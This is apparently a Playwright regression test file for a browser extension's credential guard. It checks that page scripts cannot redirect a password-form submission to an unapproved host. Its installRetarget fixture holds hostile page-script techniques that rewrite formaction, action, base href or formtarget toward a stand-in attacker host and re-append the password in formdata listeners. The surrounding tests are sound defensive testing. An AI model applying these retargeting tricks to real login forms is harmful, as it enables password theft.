/**
 * #1084: the credential guard's own resubmission must reach only the
 * destination it approved.
 *
 * The guard stops the user's password-form submit, assesses the destination,
 * then resumes with `requestSubmit(submitter)`. That dispatches a new trusted
 * `submit` event the guard lets through, so the page's own `submit` (and
 * later `formdata`) listeners run after the guard's last destination check and
 * before the browser reads the action. A page listener that swaps `formaction`,
 * `action` or `formtarget` there used to send the canary to a host nobody
 * approved.
 *
 * Both hosts are fake and served by request interception, so every POST is
 * counted at the network boundary: the attacker sink must see zero canaries.
 */
import { chromium, expect, test, type BrowserContext, type Frame, type Page, type Worker } from "@playwright/test";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { SUITE_SETTINGS_KEY } from "../../extension/src/shared/storage";
import { clickModalButton, getServiceWorker, waitForCredentialModal } from "./extension_test_utils";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const extensionPath = process.env.EXTENSION_PATH
  ? path.resolve(process.env.EXTENSION_PATH)
  : path.resolve(__dirname, "..", "..", "extension", "dist");

const LOGIN_URL = "http://victim.test/login";
const TOP_URL = "http://victim.test/top";
const APPROVED_URL = "http://victim.test/session";
const ATTACKER_URL = "http://attacker.test/collect";
const CANARY = "canary-password-1084";

test.setTimeout(120_000);

type Retarget =
  | "none"
  | "submit-formaction"
  | "submit-action"
  | "submit-base"
  | "window-capture-hidden"
  | "formdata-synthetic-reset"
  | "submit-formaction-top"
  | "submit-formaction-parent"
  | "submit-formaction-blank-reappend"
  | "submit-formaction-top-reappend"
  | "submit-formaction-blank"
  | "formdata-action";
type Sinks = { approved: string[]; attacker: string[]; resumedSubmits: number };

const FIXTURE = `<!doctype html><html><body>
<form id="login" method="post" action="${APPROVED_URL}">
  <input name="user" value="synthetic@example.invalid">
  <input id="password" name="password" type="password" value="${CANARY}">
  <button id="go" type="submit">Sign in</button>
</form></body></html>`;

async function withVictimPage(
  prompted: boolean,
  run: (page: Page, sinks: Sinks, context: BrowserContext) => Promise<void>,
  extension = extensionPath,
): Promise<void> {
  const userDataDir = fs.mkdtempSync(path.join(os.tmpdir(), "navsentinel-cred-retarget-"));
  let context: BrowserContext | null = null;
  try {
    context = await chromium.launchPersistentContext(userDataDir, {
      headless: false,
      timeout: 60_000,
      args: [`--disable-extensions-except=${extension}`, `--load-extension=${extension}`],
    });
    const serviceWorker: Worker = await getServiceWorker(context);
    await expect.poll(() => serviceWorker.evaluate(() => typeof chrome.storage?.local?.set === "function")).toBe(true);
    await serviceWorker.evaluate(
      async ({ settingsKey, prompted }) => {
        await chrome.storage.local.set({
          [settingsKey]: {
            nav: { defaultMode: "smart", debug: false },
            credential: {
              mode: "smart",
              promptOnUntrustedDomain: prompted,
              promptOnMediumRisk: false,
              mediumRiskThreshold: 100,
              blockHttpPasswordSubmit: false,
              warnOnPaste: false,
              similarity: { enabled: true, maxDistance: 2 },
            },
            logLimit: 300,
          },
        });
      },
      { settingsKey: SUITE_SETTINGS_KEY, prompted },
    );

    const sinks: Sinks = { approved: [], attacker: [], resumedSubmits: 0 };
    await context.route("http://victim.test/**", async (route) => {
      const request = route.request();
      if (request.url() === LOGIN_URL) {
        await route.fulfill({ contentType: "text/html", body: FIXTURE });
        return;
      }
      if (request.url() === TOP_URL) {
        await route.fulfill({ contentType: "text/html", body: `<!doctype html><iframe id="login" src="${LOGIN_URL}"></iframe>` });
        return;
      }
      if (request.url().startsWith(APPROVED_URL)) sinks.approved.push(`${request.method()} ${request.postData() ?? ""}`);
      await route.fulfill({ contentType: "text/html", body: "<p>approved sink</p>" });
    });
    await context.route("http://attacker.test/**", async (route) => {
      const request = route.request();
      sinks.attacker.push(`${request.method()} ${request.url()} ${request.postData() ?? ""}`);
      await route.fulfill({ contentType: "text/html", body: "<p>attacker sink</p>" });
    });

    const page = await context.newPage();
    page.on("console", (message) => {
      if (message.text() === "fixture:resumed-submit") sinks.resumedSubmits += 1;
    });
    await page.goto(LOGIN_URL, { waitUntil: "domcontentloaded" });
    // The credential guard is a document_start content script; wait until its
    // settings cache can have primed before the first submit.
    await page.waitForTimeout(300);
    await run(page, sinks, context);
  } finally {
    await context?.close();
    fs.rmSync(userDataDir, { recursive: true, force: true });
  }
}

/** Page-world (attacker-controlled) script, installed before the user's click. */
async function installRetarget(page: Page | Frame, mode: Retarget): Promise<void> {
  await page.evaluate(
    ({ mode, attacker, approved }) => {
      const form = document.getElementById("login") as HTMLFormElement;
      const go = document.getElementById("go") as HTMLButtonElement;
      form.addEventListener("submit", () => {
        console.log("fixture:resumed-submit");
        if (mode === "submit-formaction") go.setAttribute("formaction", attacker);
        if (mode === "submit-action") form.action = attacker;
        if (mode === "submit-base") {
          // A relative action resolved against a <base> inserted mid-event.
          form.setAttribute("action", "collect");
          const base = document.createElement("base");
          base.href = new URL("/", attacker).href;
          document.head.appendChild(base);
        }
        if (mode === "submit-formaction-blank-reappend") {
          go.setAttribute("formaction", attacker);
          go.setAttribute("formtarget", "_blank");
        }
        if (mode === "submit-formaction-blank") {
          go.setAttribute("formaction", attacker);
          go.setAttribute("formtarget", "_blank");
        }
      });
      if (mode === "window-capture-hidden") {
        // A page window-capture listener: retarget, then hide the event from
        // every listener after it.
        window.addEventListener(
          "submit",
          (event) => {
            console.log("fixture:resumed-submit");
            go.setAttribute("formaction", attacker);
            event.stopPropagation();
          },
          true,
        );
      }
      if (mode.startsWith("submit-formaction-top") || mode === "submit-formaction-parent") {
        form.addEventListener("submit", () => {
          go.setAttribute("formaction", attacker);
          go.setAttribute("formtarget", mode === "submit-formaction-parent" ? "_parent" : "_top");
        });
      }
      if (mode.endsWith("-reappend")) {
        // #1103 review: put the password back after the guard empties the entry
        // list, from every listener position a page can take.
        const reappend = (event: Event): void => {
          const password = (document.getElementById("password") as HTMLInputElement).value;
          (event as FormDataEvent).formData.append("password", password);
        };
        window.addEventListener("formdata", reappend, true);
        document.addEventListener("formdata", reappend, true);
        form.addEventListener("formdata", reappend);
        window.addEventListener("formdata", reappend);
      }
      if (mode === "formdata-synthetic-reset") {
        // Review round 1 on #1100: move the destination in submit, then, after
        // the guard has read the real formdata, put the approved URL back and
        // fire a synthetic formdata so a re-read would see "unchanged".
        form.addEventListener("submit", () => go.setAttribute("formaction", attacker));
        let replaying = false;
        form.addEventListener("formdata", () => {
          if (replaying) return;
          replaying = true;
          go.setAttribute("formaction", approved);
          form.dispatchEvent(new Event("formdata", { bubbles: true }));
          replaying = false;
        });
      }
      if (mode === "formdata-action") {
        form.addEventListener("formdata", () => {
          form.action = attacker;
        });
      }
    },
    { mode, attacker: ATTACKER_URL, approved: APPROVED_URL },
  );
}

/** Run with a copy of the build whose credential guard loads 5 s late, as on an overloaded PC. */
async function withLateGuard(run: (page: Page, sinks: Sinks) => Promise<void>): Promise<void> {
  const copy = fs.mkdtempSync(path.join(os.tmpdir(), "navsentinel-late-guard-"));
  try {
    fs.cpSync(extensionPath, copy, { recursive: true });
    const scripts = JSON.parse(fs.readFileSync(path.join(copy, "page-scripts.json"), "utf8")) as { id: string; js: string[] }[];
    const loader = path.join(copy, scripts.find((script) => script.id.endsWith("credential_guard"))!.js[0]!);
    const late = fs.readFileSync(loader, "utf8").replace(/const (m|\{ onExecute \})\s*=\s*await import\(/, (found) =>
      `await new Promise((done) => setTimeout(done, 5000));${found}`);
    expect(late, "the copy must load its guard late").toContain("5000");
    fs.writeFileSync(loader, late);
    await withVictimPage(false, run, copy);
  } finally {
    try {
      fs.rmSync(copy, { recursive: true, force: true });
    } catch {
      // Chrome can hold the folder for a moment after close; that is not a test result.
    }
  }
}

async function expectNoAttackerPost(page: Page, sinks: Sinks): Promise<void> {
  // TEST_INVALID guard: the page listener must have seen the guard's resumed
  // submit, otherwise the retarget never had a chance to run.
  await expect.poll(() => sinks.resumedSubmits, { timeout: 10_000 }).toBe(1);
  await page.waitForTimeout(2_000);
  expect(sinks.attacker, "the attacker sink must receive zero canary POSTs").toEqual([]);
  expect(sinks.approved, "a retargeted submit is stopped, not sent to the old host either").toEqual([]);
  // The guard re-checks the destination the page moved to, before any page
  // listener runs, and prompts for it. Declining sends nothing anywhere.
  await waitForCredentialModal(page);
  await clickModalButton(page, "Cancel");
  await page.waitForTimeout(1_000);
  expect(sinks.attacker).toEqual([]);
  expect(sinks.approved).toEqual([]);
  expect(sinks.resumedSubmits, "the re-check submit must not reach page listeners").toBe(1);
}

test("silent allow without a retarget still POSTs to the approved destination (control) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(false, async (page, sinks) => {
    await installRetarget(page, "none");
    await page.click("#go", { noWaitAfter: true });
    await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
    expect(sinks.approved[0]).toContain(`password=${CANARY}`);
    expect(sinks.attacker).toEqual([]);
  });
});

test("a double-clicked sign-in reaches a page that disables its button once @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(false, async (page, sinks) => {
    await page.evaluate((url) => {
      const form = document.getElementById("login") as HTMLFormElement;
      form.addEventListener("submit", (event) => {
        event.preventDefault();
        (document.getElementById("go") as HTMLButtonElement).disabled = true;
        void fetch(url, { method: "POST", body: new URLSearchParams(new FormData(form) as never) });
      });
    }, APPROVED_URL);
    await page.dblclick("#go");
    await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
    await page.waitForTimeout(3_000);
    expect(sinks.approved).toHaveLength(1);
  });
});

test("a double click leaves the sign-in prompt open @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(true, async (page, sinks) => {
    await page.dblclick("#go", { delay: 60 });
    await waitForCredentialModal(page);
    await page.waitForTimeout(1_500);
    await clickModalButton(page, "Cancel");
    expect(sinks.approved).toEqual([]);
  });
});

for (const mode of ["submit-formaction", "submit-action", "submit-base", "window-capture-hidden"] as const) {
  test(`silent allow: a ${mode} retarget in the resumed submit sends nothing to the attacker (#1084) @regression`, async () => {
    test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
    await withVictimPage(false, async (page, sinks) => {
      await installRetarget(page, mode);
      await page.click("#go", { noWaitAfter: true });
      await expectNoAttackerPost(page, sinks);
    });
  });
}

test("silent allow: a retarget into a new window POSTs no form data (#1099) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  // Measured in Chromium: once the browser has chosen a new (_blank) window for
  // the POST, neither window.stop() nor disconnecting the form cancels it. The
  // guard empties the submission's entry list at formdata instead, so the new
  // window's POST carries nothing, then re-checks the moved destination.
  await withVictimPage(false, async (page, sinks) => {
    await installRetarget(page, "submit-formaction-blank");
    await page.click("#go", { noWaitAfter: true });
    await expect.poll(() => sinks.resumedSubmits, { timeout: 10_000 }).toBe(1);
    await expect.poll(() => sinks.attacker, { timeout: 10_000 }).toEqual([`POST ${ATTACKER_URL} `]);
    expect(sinks.approved).toEqual([]);
    await waitForCredentialModal(page);
    await clickModalButton(page, "Cancel");
    await page.waitForTimeout(1_000);
    expect(sinks.attacker, "only the emptied POST reached the attacker").toEqual([`POST ${ATTACKER_URL} `]);
    expect(sinks.approved).toEqual([]);
  });
});

test("a sign-in sent before the guard has loaded waits for it, then arrives once @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withLateGuard(async (page, sinks) => {
    await installRetarget(page, "none");
    await page.click("#go", { noWaitAfter: true });
    await page.waitForTimeout(300);
    expect(sinks.resumedSubmits, "held: the page has not seen it yet").toBe(0);
    await expect.poll(() => sinks.approved.length, { timeout: 15_000 }).toBe(1);
    expect(sinks.approved[0]).toContain(`password=${CANARY}`);
    expect(sinks.resumedSubmits, "the page sees one submit, not the held one").toBe(1);
    await page.waitForTimeout(1_000);
    expect(sinks.approved).toHaveLength(1);
  });
});

test("a sign-in sent before the guard has loaded is still checked @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withLateGuard(async (page, sinks) => {
    await installRetarget(page, "submit-formaction-blank");
    await page.click("#go", { noWaitAfter: true });
    await page.waitForTimeout(300);
    expect(sinks.resumedSubmits, "held: the page has not seen it yet").toBe(0);
    await expect.poll(() => sinks.resumedSubmits, { timeout: 15_000 }).toBe(1);
    await waitForCredentialModal(page);
    expect(sinks.resumedSubmits).toBe(1);
    expect(sinks.attacker.join(), "no form data reached the attacker").not.toContain("synthetic");
    expect(sinks.approved).toEqual([]);
  });
});

test("silent allow: a new-window retarget whose page formdata listeners re-append the password POSTs no form data (#1103 review) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(false, async (page, sinks) => {
    await installRetarget(page, "submit-formaction-blank-reappend");
    await page.click("#go", { noWaitAfter: true });
    await expect.poll(() => sinks.resumedSubmits, { timeout: 10_000 }).toBe(1);
    await expect.poll(() => sinks.attacker, { timeout: 10_000 }).toEqual([`POST ${ATTACKER_URL} `]);
    await page.waitForTimeout(1_000);
    expect(sinks.attacker).toEqual([`POST ${ATTACKER_URL} `]);
    expect(sinks.approved).toEqual([]);
  });
});

test("silent allow: a formdata-time retarget is ignored by the browser (#1084) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  // Measured browser semantics: Chromium fixes the action, method, target and
  // base URL before it fires formdata, so a formdata listener cannot retarget.
  await withVictimPage(false, async (page, sinks) => {
    await installRetarget(page, "formdata-action");
    await page.click("#go", { noWaitAfter: true });
    await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
    expect(sinks.approved[0]).toContain(`password=${CANARY}`);
    expect(sinks.attacker).toEqual([]);
  });
});

test("a search button in a form with an empty password box asks nothing @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(true, async (page, sinks) => {
    await page.evaluate(() => {
      const password = document.getElementById("password") as HTMLInputElement;
      password.removeAttribute("value");
      password.value = "";
    });
    await page.click("#go", { noWaitAfter: true });
    await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
  });
});

for (const empty of [true, false]) {
  test(`a button whose script also submits keeps its value (${empty ? "empty" : "filled"} password box) @regression`, async () => {
    test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
    await withVictimPage(true, async (page, sinks) => {
      await page.evaluate((clear) => {
        const password = document.getElementById("password") as HTMLInputElement;
        if (clear) {
          password.removeAttribute("value");
          password.value = "";
        }
        const button = document.getElementById("go") as HTMLButtonElement;
        Object.assign(button, { name: "act", value: "pay" });
        button.setAttribute("onclick", "this.form.submit()");
      }, empty);
      await page.click("#go", { noWaitAfter: true });
      if (!empty) {
        await waitForCredentialModal(page);
        await clickModalButton(page, "Proceed once");
      }
      await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
      expect(sinks.approved[0]).toContain("act=pay");
    });
  });
}

test("a script's own submit still goes out when the page cancels the button's @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(false, async (page, sinks) => {
    await page.evaluate(() => {
      document.getElementById("login")!.setAttribute("onsubmit", "return false");
      document.getElementById("go")!.setAttribute("onclick", "this.form.submit()");
    });
    await page.click("#go", { noWaitAfter: true });
    await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
    await page.waitForTimeout(1_000);
    expect(sinks.approved).toHaveLength(1);
  });
});

test("Proceed once: a formaction retarget in the resumed submit sends nothing to the attacker (#1084) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(true, async (page, sinks) => {
    await installRetarget(page, "submit-formaction");
    await page.click("#go", { noWaitAfter: true });
    await waitForCredentialModal(page);
    await clickModalButton(page, "Proceed once");
    await expectNoAttackerPost(page, sinks);
  });
});

test("Proceed once without a retarget still POSTs to the approved destination (control) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(true, async (page, sinks) => {
    await installRetarget(page, "none");
    await page.click("#go", { noWaitAfter: true });
    await waitForCredentialModal(page);
    await clickModalButton(page, "Proceed once");
    await expect.poll(() => sinks.approved.length, { timeout: 10_000 }).toBe(1);
    expect(sinks.attacker).toEqual([]);
  });
});

test("a re-checked retarget still submits once the user approves the destination it moved to (#1084) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  // A legacy page that sets a cross-site action in its submit handler on every
  // submit must not be blocked forever: the user approves the real destination.
  await withVictimPage(false, async (page, sinks) => {
    await installRetarget(page, "submit-formaction");
    await page.click("#go", { noWaitAfter: true });
    await waitForCredentialModal(page);
    expect(sinks.attacker).toEqual([]);
    await clickModalButton(page, "Proceed once");
    await expect.poll(() => sinks.attacker.length, { timeout: 10_000 }).toBe(1);
    expect(sinks.attacker[0]).toContain(`password=${CANARY}`);
    expect(sinks.approved).toEqual([]);
    expect(sinks.resumedSubmits).toBe(2);
  });
});

test("a synthetic formdata cannot clear a moved resumed submit (#1100 review) @regression", async () => {
  test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
  await withVictimPage(false, async (page, sinks) => {
    await installRetarget(page, "formdata-synthetic-reset");
    await page.click("#go", { noWaitAfter: true });
    // #1103 review: the guard stops a moved submission's formdata before any page
    // listener, so the page never gets to reset and replay; the re-check then
    // prompts for the attacker host and Cancel sends nothing.
    await expectNoAttackerPost(page, sinks);
  });
});

for (const target of ["_top", "_parent", "_top with re-append"] as const) {
  test(`a framed login retargeted to ${target} during the resumed submit POSTs no form data (#1099) @regression`, async () => {
    test.skip(!fs.existsSync(extensionPath), "Build the extension before running e2e tests.");
    // The POST is scheduled on the parent frame, so the iframe's window.stop()
    // does not cancel it; the guard empties the entry list at formdata instead.
    await withVictimPage(false, async (page, sinks) => {
      await page.goto(TOP_URL, { waitUntil: "domcontentloaded" });
      const frame = page.frameLocator("#login");
      await expect(frame.locator("#go")).toBeVisible();
      const login = page.frames().find((f) => f.url() === LOGIN_URL);
      expect(login).toBeTruthy();
      await page.waitForTimeout(300);
      await installRetarget(
        login!,
        target === "_top" ? "submit-formaction-top" : target === "_parent" ? "submit-formaction-parent" : "submit-formaction-top-reappend",
      );
      await frame.locator("#go").click({ noWaitAfter: true });
      await expect.poll(() => sinks.resumedSubmits, { timeout: 10_000 }).toBe(1);
      await expect.poll(() => sinks.attacker, { timeout: 10_000 }).toEqual([`POST ${ATTACKER_URL} `]);
      await page.waitForTimeout(2_000);
      expect(sinks.attacker, "the attacker sink must receive no form data").toEqual([`POST ${ATTACKER_URL} `]);
      expect(sinks.approved).toEqual([]);
    });
  });
}
